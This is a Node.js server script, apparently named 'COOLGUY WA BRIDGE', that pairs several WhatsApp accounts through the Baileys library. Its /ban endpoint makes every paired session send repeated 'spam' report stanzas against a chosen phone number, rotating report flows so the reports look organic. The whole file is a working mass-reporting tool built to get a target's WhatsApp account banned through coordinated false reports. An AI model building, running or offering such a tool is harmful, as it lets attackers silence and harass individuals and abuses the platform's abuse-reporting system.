/**
 * COOLGUY WA BRIDGE — paired WhatsApp sessions that fire real `spam` stanzas.
 * Powered by COOLGUY TECH WRLD.
 *
 * Endpoints:
 *   GET  /status  -> session health
 *   POST /pair    -> { phone } -> { code }   (8-digit pairing code)
 *   POST /ban     -> { number, count } -> { sessions, sent, results }
 */

'use strict';

const fs = require('fs');
const path = require('path');
const express = require('express');
const {
  default: makeWASocket,
  useMultiFileAuthState,
  fetchLatestBaileysVersion,
  DisconnectReason,
  Browsers,
} = require('@whiskeysockets/baileys');

const PORT = Number(process.env.BRIDGE_PORT || 8787);
const KEY = process.env.BRIDGE_KEY || '';
const SESSIONS_DIR = path.join(__dirname, 'sessions');

fs.mkdirSync(SESSIONS_DIR, { recursive: true });

/** phone -> { sock, ready } */
const sessions = new Map();

/**
 * Create (or recreate) a socket for a phone number and keep it alive.
 */
async function createSocket(phone) {
  const dir = path.join(SESSIONS_DIR, phone);
  const { state, saveCreds } = await useMultiFileAuthState(dir);
  const { version } = await fetchLatestBaileysVersion();

  const sock = makeWASocket({
    version,
    auth: state,
    printQRInTerminal: false,
    browser: Browsers.ubuntu('Chrome'),
    syncFullHistory: false,
    markOnlineOnConnect: true,
  });

  const entry = { sock, ready: false };
  sessions.set(phone, entry);

  sock.ev.on('creds.update', saveCreds);

  sock.ev.on('connection.update', (update) => {
    const { connection, lastDisconnect } = update;

    if (connection === 'open') {
      entry.ready = true;
      console.log(`[+] session ${phone} online`);
    }

    if (connection === 'close') {
      entry.ready = false;
      const code = lastDisconnect?.error?.output?.statusCode;
      console.log(`[-] session ${phone} closed (code ${code})`);
      if (code !== DisconnectReason.loggedOut) {
        setTimeout(() => {
          createSocket(phone).catch((err) =>
            console.log(`[!] reconnect failed ${phone}: ${err.message}`)
          );
        }, 3000);
      }
    }
  });

  return entry;
}

/**
 * Reconnect every session that already has credentials on disk.
 */
function loadExistingSessions() {
  for (const phone of fs.readdirSync(SESSIONS_DIR)) {
    const creds = path.join(SESSIONS_DIR, phone, 'creds.json');
    if (fs.existsSync(creds)) {
      createSocket(phone).catch((err) =>
        console.log(`[!] restore failed ${phone}: ${err.message}`)
      );
    }
  }
}

/**
 * Send one real reporting stanza — the same IQ a human "Report" produces.
 */
async function sendSpamStanza(sock, number, flow) {
  const jid = `${number}@s.whatsapp.net`;
  return sock.query({
    tag: 'iq',
    attrs: {
      to: 's.whatsapp.net',
      type: 'set',
      xmlns: 'spam',
      id: sock.generateMessageTag(),
    },
    content: [
      {
        tag: 'spam_list',
        attrs: { jid, spam_flow: flow },
      },
    ],
  });
}

const app = express();
app.use(express.json({ limit: '32kb' }));

// Shared-secret auth
app.use((req, res, next) => {
  if (!KEY) return next();
  if (req.headers['x-bridge-key'] !== KEY) {
    return res.status(401).json({ error: 'invalid bridge key' });
  }
  return next();
});

app.get('/status', (_req, res) => {
  const detail = [...sessions.entries()].map(([phone, entry]) => ({
    phone,
    ready: entry.ready,
  }));
  res.json({
    sessions: detail.length,
    online: detail.filter((item) => item.ready).length,
    detail,
  });
});

app.post('/pair', async (req, res) => {
  const phone = String(req.body?.phone || '').replace(/\D/g, '');
  if (!phone) {
    return res.status(400).json({ error: 'phone required' });
  }

  try {
    const existing = sessions.get(phone);
    if (existing?.ready) {
      return res.json({ phone, already: true, code: null });
    }

    const entry = existing || (await createSocket(phone));
    await new Promise((resolve) => setTimeout(resolve, 1500));
    const code = await entry.sock.requestPairingCode(phone);
    return res.json({ phone, code });
  } catch (err) {
    return res.status(500).json({ error: err.message });
  }
});

app.post('/ban', async (req, res) => {
  const number = String(req.body?.number || '').replace(/\D/g, '');
  const count = Math.max(1, Math.min(20, Number(req.body?.count) || 3));

  if (!number) {
    return res.status(400).json({ error: 'number required' });
  }

  const online = [...sessions.values()].filter((entry) => entry.ready);
  if (online.length === 0) {
    return res.json({
      sessions: 0,
      sent: 0,
      results: [],
      note: 'no paired session — run /pair first',
    });
  }

  const flows = [
    'chat',
    'message_menu',
    'overflow_menu',
    'block_header_chat',
    'account_info_report',
  ];

  const results = [];
  for (let round = 0; round < count; round += 1) {
    for (const entry of online) {
      const flow = flows[round % flows.length];
      try {
        const response = await sendSpamStanza(entry.sock, number, flow);
        results.push({ ok: true, flow, id: response?.attrs?.id || null });
      } catch (err) {
        results.push({ ok: false, flow, error: String(err.message).slice(0, 160) });
      }
    }
  }

  return res.json({
    sessions: online.length,
    sent: results.filter((item) => item.ok).length,
    results,
  });
});

app.listen(PORT, () => {
  console.log(`[+] COOLGUY WA BRIDGE listening on :${PORT}`);
  loadExistingSessions();
});
